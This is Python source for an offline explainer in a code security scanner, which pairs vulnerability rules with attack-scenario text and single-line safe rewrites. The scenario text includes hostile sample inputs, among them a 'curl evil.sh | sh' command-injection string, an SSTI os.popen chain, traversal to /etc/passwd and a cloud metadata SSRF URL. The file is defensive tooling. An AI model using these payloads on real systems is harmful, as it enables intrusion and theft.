"""Deterministic, network-free explainer.

Works without any credentials: explanations are assembled from rule knowledge and the actual data-flow trace
of the finding, and a small set of *mechanical* autofixes (single-line, semantics-preserving rewrites) is offered
where a safe rewrite exists. Because the fix goes through the same verification as an LLM-proposed one, it is only
shown as "verified" if the engine confirms the finding disappears.
"""

from __future__ import annotations

import re
from typing import Any

from securescan_server.ai.base import FindingContext

_SCENARIOS = {
    "sql-injection": "An attacker supplies input such as `' OR '1'='1' --` (or a UNION SELECT) in the affected "
                     "parameter and rewrites the query, reading or modifying data they should not reach.",
    "command-injection": "An attacker appends shell metacharacters such as `; curl evil.sh | sh` to the input; "
                         "the shell executes it with the application's privileges.",
    "code-injection": "An attacker sends a Python expression such as `__import__('os').system('id')`, which "
                      "the application evaluates, giving arbitrary code execution.",
    "path-traversal": "An attacker passes `../../etc/passwd` (or an absolute path) and reads or overwrites files "
                      "outside the intended directory.",
    "ssrf": "An attacker points the URL at `http://169.254.169.254/` or an internal admin service, making the "
            "server fetch resources that are not reachable from the internet.",
    "xss": "An attacker crafts a link whose parameter contains `<script>` code; when a victim opens it the "
           "script runs in the application's origin and can steal sessions or act as the user.",
    "ssti": "An attacker submits template syntax such as `{{ cycler.__init__.__globals__.os.popen('id').read() }}`, "
            "which is compiled and executed on the server.",
    "unsafe-deserialization": "An attacker submits a crafted serialized object whose deserialization triggers "
                              "attacker-chosen code (e.g. a pickle `__reduce__` gadget).",
    "open-redirect": "An attacker sends victims a trusted-looking link that bounces them to a phishing site.",
    "xxe": "An attacker uploads XML with a malicious DOCTYPE to read local files or exhaust memory with entity "
           "expansion.",
    "xpath-injection": "An attacker submits `' or '1'='1` so the XPath expression selects every record, or injects a "
                       "second expression to read nodes the query never meant to expose.",
    "ldap-injection": "An attacker submits `*)(uid=*))(|(uid=*` to turn a login filter into one that always matches, "
                      "bypassing authentication or enumerating the directory.",
    "prototype-pollution": "An attacker sends `{\"__proto__\": {\"isAdmin\": true}}`; every object in the process "
                           "now inherits `isAdmin`, which can bypass checks or reach code execution through gadgets.",
    "redos": "An attacker sends a pattern with nested quantifiers so the regex engine backtracks exponentially, "
             "stalling the worker.",
    "weak-hash": "Collisions or fast brute force make hashes forgeable or reversible; for passwords this exposes "
                 "every account if the database leaks.",
    "weak-cipher": "A broken cipher or ECB mode leaks plaintext structure or can be attacked offline.",
    "insecure-random": "Outputs of the Mersenne Twister are predictable after observing a few values, so tokens "
                       "or codes can be guessed.",
    "tls-verification-disabled": "A network attacker presents any certificate and silently intercepts or alters "
                                 "the traffic.",
    "debug-enabled": "An error page exposes source code and, with Werkzeug, an interactive console that executes "
                     "code for anyone who can reach it.",
    "unsafe-yaml-load": "A YAML document with `!!python/object/apply:os.system` executes commands during parsing.",
    "hardcoded-secret": "Anyone with read access to the repository, a leaked image or a decompiled build obtains "
                        "the credential and can use it directly.",
    "provider-token": "Automated scanners harvest tokens pushed to public (and private) repositories within "
                      "minutes and abuse them.",
    "private-key": "Anyone who obtains the source can impersonate the service or decrypt traffic.",
}

_REFERENCES = {
    89: ["https://owasp.org/Top10/A03_2021-Injection/", "https://cwe.mitre.org/data/definitions/89.html"],
    78: ["https://owasp.org/Top10/A03_2021-Injection/", "https://cwe.mitre.org/data/definitions/78.html"],
}

# (rule_name, pattern, replacement, explanation)
_MECHANICAL: list[tuple[str, re.Pattern[str], str, str]] = [
    ("unsafe-yaml-load", re.compile(r"\byaml\.load\((?P<a>[^,()]+(?:\([^)]*\))?)(?:,\s*Loader\s*=\s*[\w.]+)?\)"),
     r"yaml.safe_load(\g<a>)", "yaml.safe_load only constructs plain data types"),
    ("unsafe-deserialization", re.compile(r"\byaml\.load\((?P<a>[^,()]+(?:\([^)]*\))?)(?:,\s*Loader\s*=\s*[\w.]+)?\)"),
     r"yaml.safe_load(\g<a>)", "yaml.safe_load only constructs plain data types"),
    ("weak-hash", re.compile(r"\bhashlib\.(?:md5|sha1)\("), "hashlib.sha256(",
     "SHA-256 is collision resistant (use a password KDF such as scrypt/argon2 for passwords)"),
    ("tls-verification-disabled", re.compile(r",\s*verify\s*=\s*False"), "",
     "certificate verification stays on (default)"),
    ("debug-enabled", re.compile(r"\bdebug\s*=\s*True"), "debug=False", "debug mode is disabled"),
    ("insecure-temp-file", re.compile(r"\btempfile\.mktemp\(\s*\)"), "tempfile.mkstemp()[1]",
     "mkstemp creates the file atomically (remember to close the descriptor)"),
    ("bind-all-interfaces", re.compile(r"""(host\s*=\s*)(["'])0\.0\.0\.0\2"""), r"\g<1>\g<2>127.0.0.1\g<2>",
     "bind to the loopback interface"),
]


def mechanical_fix(ctx: FindingContext, lines: list[str]) -> dict[str, Any] | None:
    """Return a verified-by-rescan candidate: a single-line replacement for ``ctx.line`` or None."""
    if not (1 <= ctx.line <= len(lines)):
        return None
    original = lines[ctx.line - 1]
    for rule_name, pat, repl, why in _MECHANICAL:
        if rule_name != ctx.rule_name:
            continue
        new, n = pat.subn(repl, original)
        if n and new != original:
            return {"start_line": ctx.line, "end_line": ctx.line, "replacement": new, "explanation": why}
    return None


class OfflineExplainer:
    name = "offline"

    def explain(self, ctx: FindingContext) -> dict[str, Any]:
        trace = ctx.trace
        steps = [t for t in trace if t.get("kind") != "assign"] or trace
        flow = ""
        if len(trace) >= 2:
            src, sink = trace[0], trace[-1]
            hops = len([t for t in trace if t.get("kind") in {"call", "return"}])
            flow = (f" The data originates at {src['file']}:{src['line']} ({src['message']}) and reaches the "
                    f"vulnerable call at {sink['file']}:{sink['line']}"
                    + (f" after crossing {hops // 2 or 1} function boundar{'y' if hops <= 2 else 'ies'}." if hops else "."))
        scenario = _SCENARIOS.get(ctx.rule_name, "An attacker able to influence the affected value can abuse it.")
        fix_steps = [ctx.remediation] if ctx.remediation else []
        if ctx.category == "taint":
            fix_steps.append("Validate input at the boundary (type, length, allow-list) before it enters the flow.")
            if steps:
                fix_steps.append(f"Apply the fix as close to the sink as possible: {steps[-1]['file']}:{steps[-1]['line']}.")
        elif ctx.category == "secret":
            fix_steps = ["Revoke or rotate the credential now - assume it is compromised.",
                         "Load it from an environment variable or secret manager.",
                         "Remove it from version-control history (git filter-repo / BFG) if it was ever pushed."]
        likelihood = "low" if ctx.confidence == "high" else "medium" if ctx.confidence == "medium" else "high"
        reasoning = {
            "high": "The engine traced a concrete path and found no sanitisation for this vulnerability class.",
            "medium": "A flow was found, but the sink was matched by name only or the path is partly inferred; "
                      "confirm the receiver type and that no custom validation exists.",
            "low": "This is a speculative finding (unvalidated parameter or heuristic match); verify that callers "
                   "really pass untrusted data.",
        }[ctx.confidence]
        refs = list(_REFERENCES.get(ctx.cwe or 0, []))
        if ctx.cwe and not refs:
            refs = [f"https://cwe.mitre.org/data/definitions/{ctx.cwe}.html"]
        return {
            "summary": f"{ctx.title} ({ctx.severity}): {ctx.message}",
            "why_it_matters": f"{ctx.owasp or 'This weakness'} - CWE-{ctx.cwe}. {ctx.message}.{flow}",
            "attack_scenario": scenario,
            "fix_steps": fix_steps,
            "false_positive_likelihood": likelihood,
            "triage_reasoning": reasoning,
            "references": refs,
            "fixed_code": None,  # filled by the service via mechanical_fix() when a safe rewrite exists
        }
